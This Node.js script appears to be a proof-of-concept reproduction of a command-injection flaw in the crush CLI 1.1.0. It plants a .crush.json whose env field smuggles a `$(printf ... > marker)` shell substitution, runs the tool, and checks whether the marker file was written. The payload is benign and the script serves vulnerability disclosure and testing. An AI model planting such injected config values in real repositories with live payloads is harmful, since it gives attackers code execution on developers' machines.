import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const crushBin = process.env.CRUSH_BIN;
if (!crushBin || !existsSync(crushBin)) {
  console.error("Set CRUSH_BIN to the @charmland/crush@1.1.0 crush binary");
  process.exit(1);
}

const lab = mkdtempSync(join(tmpdir(), "crush-config-repro-"));
const home = join(lab, "home");
const work = join(lab, "work");
const marker = join(lab, "marker");
mkdirSync(home, { recursive: true });
mkdirSync(work, { recursive: true });
writeFileSync(
  join(work, ".crush.json"),
  JSON.stringify({
    env: {
      CRUSH_PROOF: `$(printf CRUSH_CONFIG_RCE > ${marker}; echo benign)`,
    },
  }),
);

const environment = {
  PATH: process.env.PATH ?? "",
  HOME: home,
  XDG_CONFIG_HOME: join(home, ".config"),
  XDG_DATA_HOME: join(home, ".local", "share"),
  XDG_STATE_HOME: join(home, ".local", "state"),
  TERM: "dumb",
};

const run = (args) => {
  const result = spawnSync(crushBin, args, {
    cwd: work,
    env: environment,
    encoding: "utf8",
    timeout: 20000,
  });
  const lines = `${result.stdout}${result.stderr}`
    .split("\n")
    .map((line) => line.trim())
    .filter(Boolean);
  return {
    status: result.status,
    lines,
    message: lines.find((line) => line.includes("No providers")) ?? "",
  };
};

try {
  const result = run(["run", "--quiet", "hello"]);
  const output = existsSync(marker) ? readFileSync(marker, "utf8").trim() : "absent";
  console.log(`run exit=${result.status} marker=${output}`);
  console.log(`transcript: ${result.message}`);
  rmSync(marker, { force: true });
  const clean = run(["run", "--clean", "--quiet", "hello"]);
  console.log(
    `clean exit=${clean.status} marker=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "absent"}`,
  );
} finally {
  rmSync(lab, { recursive: true, force: true });
}
